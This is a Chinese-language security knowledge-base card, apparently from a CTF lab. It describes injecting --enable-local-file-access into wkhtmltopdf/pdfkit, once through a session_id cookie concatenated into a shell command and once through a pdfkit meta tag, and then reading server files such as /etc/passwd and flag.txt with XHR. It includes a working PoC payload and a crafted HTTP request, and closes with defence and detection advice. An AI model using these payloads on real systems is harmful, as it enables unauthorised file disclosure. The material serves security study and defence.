---
id: web-generic-xss-pdf-renderer-option-injection-enable-local-file-access
title: HTML 转 PDF 默认未开本地文件访问：借可控输出路径做命令参数拼接或 pdfkit meta 选项注入 --enable-local-file-access，再用 XHR file:// 读服务器文件
type: scenario
domain: web
path: web/generic/xss
technique: pdf-renderer-option-injection-enable-local-file-access
tags:
- web
- xss
- pdf
- wkhtmltopdf
- pdfkit
- file-read
- flask
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1121
  verified_at: '2026-12-13T05:46:22+08:00'
  notes: 已对照原文与26张图片核对；修正命令拼接段:注入session_id=--enable-local-file-access 1时shell解析为开关+输入1.html+输出1.pdf,返回链接按字面拼接,前置需以session_id=1生成1.html(图07的302 Location证实);删除原文没有的/environ过滤细节;pdfkit _find_options_in_meta meta注入与图10/11/12一致;dedup_review理由成立(既有wkhtmltopdf卡前提已开启该选项,本卡补前置开启手法);无比赛名/source/版本声明
url: /docs/web/generic/xss/web-generic-xss-pdf-renderer-option-injection-enable-local-file-access/
draft: false
kb_aliases:
- wkhtmltopdf 选项注入
- pdfkit meta 选项注入
- pdfkit-enable-local-file-access
- session_id 注入参数
- HTML 转 PDF 读本地文件
- --enable-local-file-access 注入
---

## 一句话结论

应用把用户可控 HTML 交给 wkhtmltopdf/pdfkit 生成 PDF 时，若未开启 `--enable-local-file-access`，页面里的 `file://` XHR 会被拦（报 "Blocked access to file"）；此时只要还有第二处可控输入能进入 wkhtmltopdf 的命令行参数——典型是输出文件名/会话 ID 直接拼进 shell 命令，或 pdfkit 初始化时从 HTML 的 `<meta name="pdfkit-...">` 读取 CLI 选项——就能注入 `--enable-local-file-access`，再用 `<script>` 同步 XHR 读 `file:///flag.txt` 等本地文件并写入 PDF 回显。

## 原理

- **渲染器的本地文件开关**：wkhtmltopdf 用 Qt WebKit 渲染，页面 JS 可以通过 `file://` 读本机文件，但默认会被限制；`--enable-local-file-access` 打开该能力。检测方式是提交 `<script>XHR file:///etc/passwd</script>`，若 PDF 输出里出现 "Warning: Blocked access to file /etc/passwd" 说明开关未开。
- **注入面一：拼接进 shell 命令的文件名**：应用常用会话 ID 构造输出路径，例如 `html_file = f"{session_id}.html"`、`pdf_file = f"{session_id}.pdf"`，再执行 `wkhtmltopdf {html_file} {pdf_file}`。session_id 来自 Cookie 且未清洗时，把 Cookie 设为 `--enable-local-file-access 1`，命令就变成 `wkhtmltopdf --enable-local-file-access 1.html --enable-local-file-access 1.pdf`：shell 拆分后 `--enable-local-file-access` 被解析为开关，`1.html` 成为输入文件（需事先以 `session_id=1` 正常提交生成），`1.pdf` 成为输出文件，而应用返回的下载链接仍按字面 `<session_id>.pdf` 拼接。
- **执行顺序要求**：先不带注入参数提交一次（如 `session_id=1`），让服务端从攻击者 URL 下载内容并写出 `1.html`；再带注入 Cookie 提交同一 URL，此时 `1.html` 已存在，wkhtmltopdf 才会把注入串当开关解析。否则输入文件不存在，会按 URL/找不到文件处理而失败。
- **注入面二：pdfkit 的 meta 选项**：Flask 应用改用 `pdfkit.from_string(html)` 时，`PDFKit.__init__` 在 source 为字符串时会调用 `_find_options_in_meta(html)`，用正则遍历 `<meta ...>` 标签，把 `name="pdfkit-<option>" content="<value>"` 转成 CLI 选项 `<option>=<value>`。于是在用户 HTML 里写 `<meta name="pdfkit-enable-local-file-access" content="">` 即等价于追加 `--enable-local-file-access`，无需控制文件名。
- **读文件载荷**：开关生效后，用同步 `XMLHttpRequest` 读 `file://` 目标文件并 `document.write` 到页面，wkhtmltopdf 渲染时内容进入 PDF；目标即使对路径做少量关键字过滤，也可换 `flag.txt`、源码、配置文件等。
- **边界**：meta 选项名要匹配 pdfkit 的前缀（默认 `pdfkit-`）与选项名转换规则，值可为空；命令拼接注入要求应用真的用 shell 拼命令且会话/文件名可控；不同渲染器（weasyprint 等）对应选项不同。

## 触发条件

- 应用把用户可控 HTML 交给 wkhtmltopdf / pdfkit 生成 PDF。
- 命令行未显式开启 `--enable-local-file-access`（或等价本地文件开关）。
- 存在至少一个可控输入进入命令行：会话 ID/输出文件名拼命令，或 HTML 内容走 `pdfkit.from_string` 触发 meta 选项解析。
- 攻击者能提交 URL/HTML 并取回 PDF。

## 利用步骤

1. 提交 `<script>var x=new XMLHttpRequest();x.open("GET","file:///etc/passwd",false);x.send();document.write(x.responseText)</script>`，确认 PDF 中出现 "Blocked access to file" 即开关未开。
2. 路径一（命令拼接）：先以 `session_id=1` 正常 POST 一次以生成 `1.html`；再把 Cookie 改为 `session_id=--enable-local-file-access 1` 重新提交同一 URL，观察返回的下载链接变为 `--enable-local-file-access 1.pdf`（实际 PDF 落盘为 `1.pdf`），说明开关生效。
3. 路径二（pdfkit meta）：在 HTML 头部加 `<meta name="pdfkit-enable-local-file-access" content="">` 后提交。
4. 用第 1 步的 XHR 载荷把目标换成 `file:///flag.txt` 或源码路径，取回 PDF 读出内容。

## PoC

```html
<meta name="pdfkit-enable-local-file-access" content="">
<script>
var x = new XMLHttpRequest();
x.open("GET", "file:///flag.txt", false);
x.send();
document.write("<pre>" + x.responseText + "</pre>");
</script>
```

命令拼接注入的请求（先不带注入跑一次，再换 Cookie）：

```http
POST /process HTTP/1.1
Cookie: session_id=--enable-local-file-access 1
Content-Type: application/x-www-form-urlencoded

url=http://attacker.example/payload.html
```

wkhtmltopdf 实际执行：`wkhtmltopdf --enable-local-file-access 1.html --enable-local-file-access 1.pdf`。

## 变体与关联

- 开关已显式开启、直接读文件的场景与 /etc/shadow 破解利用链见 [[web-generic-xss-wkhtmltopdf-local-file-read-shadow-login]]；本卡补足"服务端初始未开启时如何自行打开开关"。
- 其他 HTML 转 PDF/截图引擎（weasyprint、Chromium headless）有各自的本地文件/网络开关，思路相同：找可控输入进入命令行或配置。
- 若应用只允许 URL 不返回 PDF 原文，可把读到的文件内容拼进外带 URL 或用 PDF 元数据/页面渲染差异做盲读。

## 检测与防御

- 代码侧：构造 wkhtmltopdf 命令时使用参数数组而非 shell 字符串拼接，输出路径用固定随机名并校验字符集；升级 pdfkit 并显式传 options，禁用/过滤 HTML 中的 `<meta name="pdfkit-*">`。
- 配置侧：不需要本地文件时不要加 `--enable-local-file-access`；需要时限定工作目录与可读范围（容器最小化文件系统）。
- 检测：PDF 生成请求中出现 `--enable-local-file-access`、`pdfkit-` meta 标签、`file://` XHR 关键字；输出文件名异常（以 `--` 开头）；渲染日志出现 "Blocked access to file" 后紧跟成功读取。
